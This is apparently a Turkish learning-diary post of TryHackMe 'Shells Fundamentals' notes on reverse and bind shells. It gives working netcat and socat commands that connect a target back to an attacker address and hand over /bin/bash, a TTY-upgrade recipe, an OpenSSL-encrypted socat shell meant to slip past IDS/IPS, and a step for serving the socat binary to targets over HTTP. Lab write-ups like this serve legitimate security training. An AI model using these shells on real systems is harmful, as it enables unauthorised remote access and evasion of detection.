---
no: 11
title: "Shells Fundamentals: Reverse Shell, Bind Shell, Netcat ve Socat"
summary: "TryHackMe Shells Fundamentals odasından notlar: reverse ve bind shell farkı, netcat'in sınırları, düzgün bir TTY'ye geçmek ve socat ile şifreli shell."
section: pentest
series: Pentest Temelleri
part: 2
tags: [pentest, tryhackme, reverse shell, bind shell, netcat, socat]
---

Bugün TryHackMe'de [Shells Fundamentals](https://tryhackme.com/room/shellsfundamentals) odasını çalıştım. Kısaca reverse shell ile bind shell'in farkına, netcat ve socat'a baktım.

## Reverse shell mi, bind shell mi?

**Reverse shell**'de kendi makinemizde bir listener açıyoruz. Hedefte bir payload çalıştırıyoruz, payload da "beni ara" der gibi bizim açtığımız porta bağlanıyor. Yani bağlantıyı hedef başlatıyor, biz sadece bekliyoruz.

**Bind shell** bunun tam tersi. Hedef makinede bir port açıyoruz, o porta bağlanan da biz oluyoruz.

Özetle:

- **Reverse shell:** Portu biz açıyoruz, hedef bize bağlanıyor.
- **Bind shell:** Portu hedefte açıyoruz, biz ona bağlanıyoruz.

İkisinin de amacı aynı: Hedefte bir payload çalıştırıp shell'i ele geçirmek.

## Netcat ile reverse ve bind shell

Netcat (`nc`), ağ bağlantıları üzerinden veri okuyup yazan basit bir Unix aracı. "Ağın İsviçre çakısı" diye de biliniyormuş.

**Reverse shell** için kendi makinemizde bir listener açıyoruz:

```bash
nc -lvnp 4444
```

Hedefte ise bize geri bağlanan payload'u çalıştırıyoruz:

```bash
nc <saldirgan-ip> 4444 -e /bin/bash
```

**Bind shell** içinse portu hedefte açıyoruz:

```bash
# hedef
nc -lvnp 4444 -e /bin/bash
# saldırgan
nc <hedef-ip> 4444
```

Buradaki `-l` dinle, `-v` ayrıntılı çıktı, `-n` DNS çözümlemesi yapma, `-p` port anlamına geliyor.

Ama netcat veriyi şifrelemiyor, her şey düz metin olarak gidiyor. Gerçek hayatta bu bir sorun, çünkü IDS/IPS sistemleri trafiği görüp saldırıyı tespit edebiliyor. Bu yüzden sahada daha çok şifreli kanallar tercih ediliyor: socat ile SSL, SSH tünelleme ya da Cobalt Strike, Metasploit Meterpreter gibi C2 framework'leri.

Gerçi man sayfasını okurken SSL seçenekleri de gözüme çarptı. İki makine arasında veri aktarıp Wireshark ile şifreli ve şifresiz trafiği karşılaştırmak güzel bir deneme olurdu.

## TTY nedir, niye "shell'i düzeltiyoruz"?

Netcat'ten gelen ham shell aslında tam bir terminal değil. Yani tab ile tamamlama çalışmıyor, ok tuşlarıyla geçmiş komutlara bakamıyoruz, `Ctrl+C`'ye basınca komutu değil shell'in kendisini kapatıyoruz, `nano`/`vim` gibi araçlar düzgün açılmıyor. Kısacası rahatsız.

İşte bu ham shell'i gerçek bir terminale (TTY) yükseltince bunların hepsi düzeliyor. Klasik yol şu: Önce Python ile bir pty açıyoruz:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Sonra shell'i biraz daha oturaklı hale getiriyoruz:

```bash
export TERM=xterm
# Ctrl+Z ile shell'i arka plana atıyoruz
stty raw -echo; fg
```

`TERM=xterm` ok tuşları ve `clear` gibi şeyleri çalışır hale getiriyor, `stty raw -echo` ise yerel terminalimizin araya girmesini engelleyip tab tamamlama, `Ctrl+C` gibi tuşların doğrudan uzak shell'e gitmesini sağlıyor.

## Hangisini ne zaman kullanalım?

Duruma göre seçiyoruz:

- **Netcat:** Basit işler için yeterli.
- **rlwrap + netcat:** Terminalde biraz daha rahat etmek istiyorsak netcat'i rlwrap ile açabiliyoruz; komut geçmişi ve satır düzenleme gibi şeyler kolaylaşıyor.
- **Socat:** Şifreli veri alışverişi için daha gelişmiş bir araç. Gerçek hayatta en çok bu kullanılacak gibi görünüyor.

## Socat ile shell

Socat ile basit bir reverse shell şöyle. Dinleyen tarafta (bizde):

```bash
socat -d -d TCP-LISTEN:4444 STDOUT
```

Hedefte:

```bash
socat TCP:<saldirgan-ip>:4444 EXEC:/bin/bash
```

Socat'ın güzel yanı, bize doğrudan stabil bir TTY de verebiliyor olması. Dinleyen tarafta:

```bash
socat TCP-LISTEN:4444,reuseaddr FILE:`tty`,raw,echo=0
```

Hedefte:

```bash
socat TCP:<saldirgan-ip>:4444 EXEC:"bash -li",pty,stderr,setsid,sigint,sane
```

Böylece yukarıdaki pty uğraşına gerek kalmadan düzgün bir terminal geliyor.

## Socat ile şifreli shell

Şimdi işin şifreli kısmına gelelim. Önce `openssl` ile self-signed bir sertifika üretiyoruz:

```bash
openssl req -newkey rsa:2048 -nodes -keyout shell.key -x509 -days 362 -out shell.crt
```

Key ile cert'i tek bir `.pem` dosyasında birleştiriyoruz:

```bash
cat shell.key shell.crt > shell.pem
```

Dinleyen tarafta (bizde) bu sertifikayla açıyoruz:

```bash
socat OPENSSL-LISTEN:4443,cert=shell.pem,verify=0 -
```

Hedefte:

```bash
socat OPENSSL:<saldirgan-ip>:4443,verify=0 EXEC:/bin/bash
```

`verify=0` sertifika doğrulamasını kapatıyor; self-signed sertifika kullandığımız için gerekiyor.

Peki hedefte socat kurulu değilse? O zaman kendi makinemizdeki socat dosyasını sunuyoruz, hedef de `wget` ile bizden çekiyor. Dosyayı hedefte `socat` adıyla kaydetmek zorunda da değiliz. Dosyaları sunmak için en pratik yol Python'ın basit HTTP sunucusu:

```bash
sudo python3 -m http.server 80
```

Bu komut, bulunduğumuz dizindeki dosyaları 80 portunda yayınlıyor. (80 ayrıcalıklı port olduğu için `sudo` gerekiyor; 8000 gibi yüksek bir port seçersen `sudo`'ya gerek kalmaz.)

> **Lesson learned**
> Reverse ve bind shell'in özü aynı: Hedefte payload çalıştırıp shell'i ele geçirmek. Asıl fark bağlantıyı kimin başlattığı. Netcat öğrenmek için harika ama trafiği düz metin gönderiyor ve verdiği shell ham. Gerçek hayatta şifreli kanallar (socat + SSL, SSH, C2) ve düzgün bir TTY şart.
